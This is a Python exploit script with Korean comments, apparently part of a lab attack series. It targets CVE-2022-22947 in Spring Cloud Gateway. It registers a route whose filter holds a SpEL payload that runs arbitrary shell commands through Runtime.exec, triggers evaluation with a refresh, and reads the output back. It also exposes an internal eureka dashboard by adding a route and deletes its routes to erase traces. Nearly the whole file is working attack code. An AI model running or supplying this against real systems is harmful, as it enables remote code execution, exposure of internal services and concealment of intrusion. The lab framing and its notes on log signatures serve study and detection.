#!/usr/bin/env python3
"""4단계 - 권한 상승·원격코드실행: CVE-2022-22947.

Spring Cloud Gateway 의 actuator 엔드포인트가 노출·비보호 상태면, 라우트를 새로 등록할 때
필터 인자에 넣은 SpEL 이 평가되어 임의 코드가 실행된다. 영향 버전: 3.1.0 이하, 3.0.6 이하.

공격 흐름(로그에서 이 세 요청이 연달아 보이면 RCE 시도다):
  1) POST /actuator/gateway/routes/<이름>   악성 라우트 등록
  2) POST /actuator/gateway/refresh         라우트 갱신(이때 SpEL 평가)
  3) GET  /actuator/gateway/routes          명령 실행 결과가 응답에 들어 있다

이어서 RCE 없이도 라우트 추가만으로 내부 서비스(eureka 대시보드)를 외부에 새로 노출시키는
경로를 확인하고, 흔적을 지우는 DELETE 까지 재현한다.

사용: python3 05_rce_gateway.py [실행할 명령]
"""
import json
import random
import re
import string
import sys

import labhttp as L

STAGE = "4-rce-cve-2022-22947"
ROUTES = "actuator/gateway/routes"
DEFAULT_CMD = ("id; hostname; echo LAB-RCE-MARKER > /tmp/lab-rce-marker; "
               "ls -l /tmp/lab-rce-marker; date -u +%Y-%m-%dT%H:%M:%SZ")


def spel_exec(command):
    """명령을 실행해 표준출력을 돌려주는 SpEL 식. 공개 PoC 와 같은 형태다."""
    # SpEL 문자열 리터럴은 작은따옴표이고, 안의 작은따옴표는 두 번 쓴다.
    safe = command.replace("'", "''")
    return ("#{new String(T(org.springframework.util.StreamUtils).copyToByteArray("
            "T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','" + safe + "'})"
            ".getInputStream()))}")


def add_route(route_id, definition, note):
    return L.request("POST", L.url(f"{ROUTES}/{route_id}"), body=definition, stage=STAGE, note=note)


def refresh(note):
    row, body = L.request("POST", L.url("actuator/gateway/refresh"), stage=STAGE, note=note)
    return row, L.as_json(body)


def list_routes(note):
    row, body = L.request("GET", L.url(ROUTES), stage=STAGE, note=note)
    return row, body.decode("utf-8", "replace")


def delete_route(route_id, note):
    return L.request("DELETE", L.url(f"{ROUTES}/{route_id}"), stage=STAGE, note=note)


def main():
    command = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_CMD
    route_id = "lab-" + "".join(random.choices(string.ascii_lowercase, k=6))
    evidence = {"cve": "CVE-2022-22947", "route_id": route_id, "command": command}

    L.log(f"=== 4단계 RCE: CVE-2022-22947 (route id: {route_id}) ===")
    _, before = list_routes("routes before")
    evidence["routes_before"] = sorted(set(re.findall(r'"route_id":"([^"]+)"', before)))

    # 1) 악성 라우트 등록
    definition = {
        "id": route_id,
        "uri": "http://example.com",
        "order": 0,
        "filters": [{"name": "AddResponseHeader",
                     "args": {"name": "X-Lab-Result", "value": spel_exec(command)}}],
    }
    evidence["payload"] = definition
    row, _ = add_route(route_id, definition, "create malicious route")
    evidence["create_status"] = row["status"]

    # 2) 라우트 갱신 → SpEL 평가
    row, _ = refresh("refresh")
    evidence["refresh_status"] = row["status"]

    # 3) 결과 확인. 두 번 요청해 매번 다시 실행되는지도 기록한다.
    outputs = []
    for attempt in (1, 2):
        row, text = list_routes(f"read result #{attempt}")
        match = re.search(r"\[AddResponseHeader[^\]]*\]", text)
        outputs.append({"status": row["status"], "filter": match.group(0) if match else None})
    evidence["route_reads"] = outputs

    for attempt, item in enumerate(outputs, 1):
        L.log(f"라우트 조회 #{attempt}: HTTP {item['status']}")
        if item["filter"]:
            print("  " + item["filter"].replace("\\n", "\n  "))
    executed = any(item["filter"] and "uid=" in item["filter"] and "/tmp/lab-rce-marker" in item["filter"]
                   for item in outputs)
    evidence["rce_confirmed"] = executed
    L.log(f"RCE 확인: {executed}")

    # 4) 흔적 제거: 라우트 삭제 후 갱신
    row, _ = delete_route(route_id, "delete malicious route")
    evidence["delete_status"] = row["status"]
    refresh("refresh after delete")

    # ── 라우트 추가만으로 내부 서비스 노출 (RCE 없이) ──
    L.log("--- 내부 서비스 노출: eureka 대시보드로 가는 라우트 추가 ---")
    internal_id = "lab-eureka"
    internal = {
        "id": internal_id,
        "uri": "http://eureka-server:8761",
        "order": 0,
        "predicates": [{"name": "Path", "args": {"_genkey_0": "/lab-eureka/**"}}],
        "filters": [{"name": "RewritePath",
                     "args": {"_genkey_0": "/lab-eureka/(?<remaining>.*)", "_genkey_1": "/${remaining}"}}],
    }
    add_route(internal_id, internal, "expose eureka via new route")
    refresh("refresh for eureka route")
    row, body = L.request("GET", L.url("lab-eureka/"), stage=STAGE, note="eureka dashboard via gateway")
    evidence["eureka_route"] = {"status": row["status"], "bytes": row["resp_bytes"],
                                "is_eureka": b"Eureka" in body}
    L.log(f"GET /lab-eureka/ -> {row['status']} ({row['resp_bytes']} B, Eureka 페이지: {b'Eureka' in body})")
    delete_route(internal_id, "delete eureka route")
    refresh("refresh after cleanup")

    _, after = list_routes("routes after")
    evidence["routes_after"] = sorted(set(re.findall(r'"route_id":"([^"]+)"', after)))
    L.save("rce-cve-2022-22947.json", evidence)
    L.log(f"라우트 수: 공격 전 {len(evidence['routes_before'])}개 → 정리 후 {len(evidence['routes_after'])}개")
    L.log("저장: rce-cve-2022-22947.json")


if __name__ == "__main__":
    main()
